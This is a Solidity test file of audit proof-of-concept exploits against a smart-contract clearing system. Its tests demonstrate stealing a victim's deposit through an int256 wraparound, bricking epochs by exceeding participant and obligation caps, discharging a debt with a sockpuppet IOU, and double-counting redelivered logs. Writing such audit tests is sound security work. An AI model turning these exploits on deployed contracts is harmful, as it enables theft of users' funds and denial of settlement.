// SPDX-License-Identifier: MIT
pragma solidity ^0.8.29;

import { IPayable } from "@reactive/src/interfaces/IPayable.sol";
import { Vm } from "forge-std/Vm.sol";
import { IReactive } from "@reactive/src/interfaces/IReactive.sol";
import { ObligationLedger } from "../../src/clearing/ObligationLedger.sol";
import { ClearingEngine } from "../../src/clearing/ClearingEngine.sol";
import { SettlementVault } from "../../src/clearing/SettlementVault.sol";
import { IERC20Minimal } from "../../src/interfaces/IERC20Minimal.sol";
import { OmniTest } from "../utils/OmniHarness.sol";
import { MockToken } from "../mocks/Tokens.sol";

/// @dev Accepts requestCallbackV_1_0 and does nothing, for gas measurement.
contract NoopSystem {
    fallback() external payable { }
}

/// @notice AUDIT PoCs for the clearing slice (ObligationLedger -> ClearingEngine -> SettlementVault).
///         Each test is named after the finding ID in .tools/audit/contracts.md and passes when the issue is PRESENT.
contract ClearingAuditPoC is OmniTest {
    uint256 internal constant MAX_PARTICIPANTS = 8;
    uint256 internal constant MAX_OBLIGATIONS = 16;

    ObligationLedger internal ledger;
    ClearingEngine internal engine;
    SettlementVault internal vault;
    MockToken internal token;

    address internal clearer = makeAddr("clearer");
    address internal A = makeAddr("A");
    address internal B = makeAddr("B");
    address internal C = makeAddr("C");
    address internal M = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        token = new MockToken();
        ledger = new ObligationLedger(address(token), clearer, MAX_OBLIGATIONS);
        uint256 nonce = vm.getNonce(address(this));
        address predictedVault = vm.computeCreateAddress(address(this), nonce + 1);
        engine = new ClearingEngine{ value: 1 ether }(
            SEPOLIA, address(ledger), BASE_SEPOLIA, predictedVault, 600_000, MAX_PARTICIPANTS
        );
        vault = new SettlementVault(IPayable(payable(address(proxy))), address(engine), IERC20Minimal(address(token)));
        require(address(vault) == predictedVault, "vault prediction");

        address[3] memory who = [A, B, C];
        for (uint256 i; i < 3; ++i) {
            token.mint(who[i], 1_000_000);
            vm.startPrank(who[i]);
            token.approve(address(vault), type(uint256).max);
            vault.deposit(500_000);
            vm.stopPrank();
        }
    }

    // ----------------------------------------------------------------- helpers

    function _recordRegister(address debtor, address creditor, uint256 amount)
        internal
        returns (IReactive.LogRecord memory)
    {
        vm.recordLogs();
        vm.prank(debtor);
        ledger.register(creditor, amount);
        return _lastAsRecord();
    }

    function _recordClose() internal returns (IReactive.LogRecord memory) {
        vm.recordLogs();
        vm.prank(clearer);
        ledger.requestClearing();
        return _lastAsRecord();
    }

    function _lastAsRecord() internal view returns (IReactive.LogRecord memory r) {
        Vm.Log[] memory logs = vm.getRecordedLogs();
        Vm.Log memory l = logs[logs.length - 1];
        r.chainId = SEPOLIA;
        r.contractAddress = address(ledger);
        r.topic0 = uint256(l.topics[0]);
        if (l.topics.length > 1) r.topic1 = uint256(l.topics[1]);
        if (l.topics.length > 2) r.topic2 = uint256(l.topics[2]);
        if (l.topics.length > 3) r.topic3 = uint256(l.topics[3]);
        r.data = l.data;
        r.opCode = l.topics.length;
        r.txHash = uint256(keccak256(abi.encode(l.data, block.number, gasleft())));
    }

    /// @dev Deliver without bubbling a revert, so a test can observe that react() reverted.
    function _tryDeliver(IReactive.LogRecord memory r) internal returns (bool ok) {
        vm.prank(SYSTEM_ADDR);
        (ok,) = address(engine).call(abi.encodeCall(IReactive.react, (r)));
    }

    // --------------------------------------------------------------- C-01

    /// @notice C-01: `int256(o.amount)` in ClearingMath wraps. Registering a debt of (2^256 - X) to a victim turns
    ///         into "victim owes attacker X". The vault then moves X of the victim's deposit to the attacker, who
    ///         withdraws it. The attacker deposited nothing.
    function test_C01_forgedDebtViaInt256WrapStealsVictimDeposit() public {
        uint256 steal = 400_000;
        // M "owes" A an absurd amount. In two's complement this is -400,000.
        deliver(address(engine), _recordRegister(M, A, type(uint256).max - steal + 1));
        deliver(address(engine), _recordClose());
        assertTrue(engine.cleared(0));
        assertEq(pump(), 1, "settlement callback delivered");

        assertEq(vault.balanceOf(A), 500_000 - steal, "victim debited");
        assertEq(vault.balanceOf(M), steal, "attacker credited without depositing");

        uint256 before = token.balanceOf(M);
        vm.prank(M);
        vault.withdraw(steal);
        assertEq(token.balanceOf(M) - before, steal, "attacker walks away with victim funds");
    }

    /// @notice C-01 (second effect): an amount >= 2^255 makes the int256 arithmetic overflow, so react() reverts and
    ///         the epoch can never clear. One such obligation poisons every honest obligation in the epoch.
    function test_C01_hugeAmountMakesReactRevertAndEpochUnclearable() public {
        deliver(address(engine), _recordRegister(A, B, 100));
        deliver(address(engine), _recordRegister(M, C, uint256(1) << 255));
        bool ok = _tryDeliver(_recordClose());
        assertFalse(ok, "react() reverted on the close log");
        assertFalse(engine.cleared(0), "epoch 0 is permanently uncleared");
        assertEq(system.requestCount(), 0);
    }

    // --------------------------------------------------------------- C-02

    /// @notice C-02: the ledger does not cap participants, the engine does (ClearingMath reverts TooManyParticipants
    ///         inside react()). Anyone can register 1-wei debts to fresh addresses so the epoch exceeds
    ///         MAX_PARTICIPANTS. react() reverts on the last log and the epoch never clears.
    function test_C02_participantCapOverflowRevertsReactAndBricksEpoch() public {
        deliver(address(engine), _recordRegister(A, B, 100));
        deliver(address(engine), _recordRegister(B, C, 80));
        // Attacker adds 6 fresh creditors: A, B, C, M + 6 = 10 participants > 8.
        for (uint256 i = 1; i <= 6; ++i) {
            deliver(address(engine), _recordRegister(M, address(uint160(0xD000 + i)), 1));
        }
        bool ok = _tryDeliver(_recordClose());
        assertFalse(ok, "react() reverted (TooManyParticipants)");
        assertFalse(engine.cleared(0), "honest A->B / B->C obligations never settle");
    }

    /// @notice C-02 (variant): MAX_OBLIGATIONS_PER_EPOCH is global and first-come. An attacker fills the epoch and
    ///         every honest registration reverts EpochFull until the clearer closes it.
    function test_C02_epochCanBeFilledBySpam() public {
        for (uint256 i; i < MAX_OBLIGATIONS; ++i) {
            vm.prank(M);
            ledger.register(address(uint160(0xD000 + i)), 1);
        }
        vm.prank(A);
        vm.expectRevert(ObligationLedger.EpochFull.selector);
        ledger.register(B, 100);
    }

    // --------------------------------------------------------------- C-03

    /// @notice C-03: netting lets a debtor discharge a real debt with a worthless IOU from a throwaway address.
    ///         B owes C 100 and has funds. B's sockpuppet S (no deposit) registers "S owes B 100". Netting cancels
    ///         B's position, the only payment is S -> C, which is a pure shortfall. B keeps its money; C is left
    ///         with a claim on an empty address.
    function test_C03_sockpuppetIouDischargesRealDebt() public {
        address S = makeAddr("sockpuppet-of-B");
        deliver(address(engine), _recordRegister(B, C, 100));
        deliver(address(engine), _recordRegister(S, B, 100));
        deliver(address(engine), _recordClose());
        assertEq(pump(), 1);

        assertEq(vault.balanceOf(B), 500_000, "B paid nothing");
        assertEq(vault.balanceOf(C), 500_000, "C received nothing");
        assertEq(vault.shortfall(0, S, C), 100, "C's claim is now on the empty sockpuppet");
        assertEq(vault.shortfall(0, B, C), 0, "no claim against B remains");

        vm.prank(B);
        vault.withdraw(500_000); // B exits with everything
    }

    // --------------------------------------------------------------- C-04

    /// @notice C-04: the engine does not de-duplicate ObligationRegistered by (epoch, seq). A redelivered log is
    ///         counted twice, the count reaches `need` early, the epoch clears with the wrong set, and the genuine
    ///         missing obligation is dropped when it finally arrives. Contradicts CLEARING_DESIGN invariant 5.
    function test_C04_redeliveredObligationIsDoubleCountedAndRealOneDropped() public {
        IReactive.LogRecord memory r0 = _recordRegister(A, B, 100);
        IReactive.LogRecord memory r1 = _recordRegister(B, A, 100); // genuinely cancels r0
        IReactive.LogRecord memory close = _recordClose(); // announces 2

        deliver(address(engine), r0);
        deliver(address(engine), r0); // redelivery
        deliver(address(engine), close);
        assertTrue(engine.cleared(0), "cleared with {r0, r0} instead of {r0, r1}");
        deliver(address(engine), r1); // silently ignored now
        assertEq(engine.obligationsSeen(0), 2);
        pump();

        // Correct netting of {A->B 100, B->A 100} moves nothing. What happened: A paid B 200.
        assertEq(vault.balanceOf(A), 500_000 - 200);
        assertEq(vault.balanceOf(B), 500_000 + 200);
    }

    // ------------------------------------------------------- gas (checked sound)

    /// @notice Upper bound on applyNetting gas: 7 payments (the most MAX_PARTICIPANTS = 8 allows), every payer
    ///         partially funded so each payment writes the payer, a FRESH receiver slot and a FRESH shortfall slot.
    ///         The engine cannot produce 7 distinct payer/receiver pairs within 8 participants, so this overestimates.
    function test_gas_applyNettingWorstCaseFitsCallbackLimit() public {
        address[] memory from = new address[](7);
        address[] memory to = new address[](7);
        uint256[] memory amt = new uint256[](7);
        for (uint256 i; i < 7; ++i) {
            from[i] = address(uint160(0xF000 + i));
            to[i] = address(uint160(0xF100 + i));
            amt[i] = 100;
            token.mint(from[i], 1);
            vm.startPrank(from[i]);
            token.approve(address(vault), 1);
            vault.deposit(1);
            vm.stopPrank();
        }
        // Direct call as the proxy, so only the vault's own execution is measured.
        vm.prank(address(proxy));
        uint256 g = gasleft();
        vault.applyNetting(address(engine), 9, from, to, amt);
        uint256 used = g - gasleft();
        emit log_named_uint("applyNetting worst-case gas (vault only)", used);
        assertLt(used, 600_000, "fits the deploy.sh default CALLBACK_GAS (600k) before proxy deductions");
    }

    /// @notice Gas of the react() that clears a full epoch (16 obligations, 8 participants). Reported, not asserted
    ///         against a network limit, because the Lasna per-react gas limit is not pinned in this repo.
    function test_gas_reactClearingFullEpoch() public {
        address[8] memory p;
        for (uint256 i; i < 8; ++i) {
            p[i] = address(uint160(0xA000 + i));
        }
        for (uint256 i; i < MAX_OBLIGATIONS; ++i) {
            deliver(address(engine), _recordRegister(p[i % 8], p[(i * 3 + 1) % 8], 1000 + i * 7));
        }
        IReactive.LogRecord memory close = _recordClose();
        // Replace the recording mock (which SSTOREs the whole payload) with a no-op, so only the engine is measured.
        vm.etch(SYSTEM_ADDR, address(new NoopSystem()).code);
        uint256 g = gasleft();
        deliver(address(engine), close);
        uint256 used = g - gasleft();
        assertTrue(engine.cleared(0));
        emit log_named_uint("react(close) gas, 16 obligations / 8 participants", used);
    }
}
